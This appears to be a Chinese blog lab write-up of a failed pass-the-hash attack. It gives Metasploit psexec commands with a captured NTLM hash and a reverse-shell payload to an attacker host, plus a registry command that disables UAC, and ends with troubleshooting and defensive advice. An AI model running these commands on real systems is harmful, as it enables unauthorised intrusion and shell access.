原文地址：http://mp.weixin.qq.com/s?__biz=Mzg5NDgzNjU4Mw==&mid=2247490867&idx=1&sn=91654abda47aa4dda369f2f53ed2f5d7&chksm=c018d73bf76f5e2d58142ab14f7e600c4beef98b5ade369111927e08befe4f11ab9a3cf83690

# 14 内网渗透 Hash 传递攻击：不破明文密码，直接换 SYSTEM 会话

公众号：菜鸟学安全 | 作者：炫彩之星 | 发布时间：2026-11-30 08:30

![封面图](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_01.jpg)


![](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_02.png)

内网里常遇到这种情况：hash 抓到了一把，但扔进破解工具跑半天跑不出明文。Hash 传递攻击（Pass-the-Hash）就是为这种情况准备的——不需要知道明文密码，直接拿 NTLM Hash 当凭证去打 psexec，成功的话返回一个 SYSTEM 权限的会话。

这篇拿靶场环境走一遍完整流程：CS 上线抓 Administrator 的 hash，用 MSF 的 psexec 模块做传递攻击；第一轮被 win7 的 UAC 拦下，就进会话改注册表把 UAC 关掉，重启再打一轮；最后没打通，把失败原因也一并复盘进去。

先说清楚：这是一次练习记录，最终没有打通，文末把「为什么没打通」分析得很具体——对只想看成功案例的人来说这篇可能有点扫兴，但踩坑过程比成功截图值钱。

## 一、原理与前提：拿 Hash 当密码用

Hash 传递攻击的原理一句话：Windows 网络认证接受 NTLM Hash 作为凭证，所以不需要还原明文，把抓到的 hash 直接塞给认证过程就行。前提条件是目标必须开放 445 端口（SMB）。

第一步先拿 hash。在 kali 里尝试抓取没成功，于是让靶机 CS 上线，用 CS 来获取：

![CS 上线抓取 hash](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_03.png)

抓到 Administrator 的 hash：

```
aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
```

## 二、psexec 模块：用 MSF 打第一轮

打开 MSF，使用 psexec 模块：

![选择 psexec 模块](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_04.png)

```
use exploit/windows/smb/psexec
show options
set rhost 192.168.52.143            # 目标机器，必须开放 445
set smbuser root                    # 设置账号
set smbpass <抓到的hash值>           # 直接填 hash，不用明文
set payload windows/meterpreter/reverse_tcp
ifconfig
set lhost 192.168.101.164
set lport 3333
exploit
```

![模块参数设置示例](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_05.png)

实战时按抓到的凭据填真实参数：

```
set rhost 192.168.52.143
set smbuser Administrator
set smbpass aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0
set payload windows/meterpreter/reverse_tcp
ifconfig
set lhost 192.168.231.128
set lport 3333
exploit
```

![实打时的参数配置](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_06.png)

攻击失败了。原因很直接：win7 开着 UAC 访问控制，远程登录会被拦。

![攻击失败，UAC 在拦](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_07.png)

## 三、关 UAC：改注册表后重启再打

UAC 的开关在注册表里，路径：

```
HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System
```

三个键值的含义：

• `ConsentPromptBehaviorAdmin`：通知强度级别

• `EnableLUA`：是否开启 UAC

• `PromptOnSecureDesktop`：桌面是否变黑

四个级别对应的键值：

| UAC 级别 | ConsentPromptBehaviorAdmin | EnableLUA | PromptOnSecureDesktop |
| --- | --- | --- | --- |
| 高 | 2 | 1 | 1 |
| 中 | 5 | 1 | 1 |
| 低 | 5 | 1 | 0 |
| 关闭 | 0 | 0 | 0 |

也就是说，想关掉 UAC，把 `EnableLUA` 改成 0 就行。回到会话里操作：

```
sessions
sessions -i 2
```

![进入已有会话](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_08.png)

```
shell
reg.exe ADD HKEY_LOCAL_MACHINE\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System /v EnableLUA /t REG_DWORD /d 0 /f
```

![写入注册表关闭 UAC](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_09.png)

写入成功。这个改动要重启才生效：

```
shutdown -r
```

![重启靶机使配置生效](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_10.png)

重启完回靶机看一眼，UAC 已经关了。

## 四、结果与复盘：关了 UAC 还是没打通

重新执行 psexec 传递攻击：

![再次攻击仍未成功](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_11.png)

很遗憾，还是没有成功，当时没想明白为什么。攻击成功的话，会返回一个 SYSTEM 会话，长这样（参考案例）：

![成功案例的会话效果](14_内网渗透_Hash_传递攻击：不破明文密码，直接换_SYSTEM_会话_img_12.png)

事后复盘，最可能的原因其实藏在那串 hash 本身：

• **抓到的可能是个空密码账号**。`31d6cfe0d16ae931b73c59d7e0c089c0` 是「空密码」的 NTLM 哈希——这个值一出现，基本说明该账号密码为空（或者只抓到了 LM 部分）。而 Windows 默认策略「使用空密码的本地账户只允许控制台登录」会直接拒绝空密码账号的网络登录，psexec 自然打不进去。UAC 关不关反而是次要的

• **本地管理员的远程令牌过滤**。如果目标用的是本地管理员账号（非域账号），远程认证拿到的默认是被过滤权限的令牌，除非把 `LocalAccountTokenFilterPolicy` 设为 1。这一步原文没做，也可能卡在这

下次再遇到同样情况，排查顺序应该是：先确认抓到的 hash 是不是空密码值，再检查 445 通不通、账号是不是管理员组、本地账号是否需要改 `LocalAccountTokenFilterPolicy`，最后才是 UAC。

## 写在最后

这篇的收获不在「打通了」，而在两个认知：一是 Hash 传递攻击的本质是把 NTLM Hash 当凭证直接用，根本不需要破解；二是失败时的排查要有顺序——凭据本身 → 网络可达性 → 账号权限 → 策略限制，一层层排，比盲目重试快得多。

防御角度对号入座：管理员账号密码定期轮换并保证非空；默认开启「空密码仅限控制台登录」策略不要改；域环境外的机器限制本地管理员远程登录；终端侧盯 445 端口上异常的 SMB 认证行为。掐住任何一环，这类攻击都打不进来。

ATT&CK 实战系列还在继续，Hash 传递的完整打通版本，下一期补上。
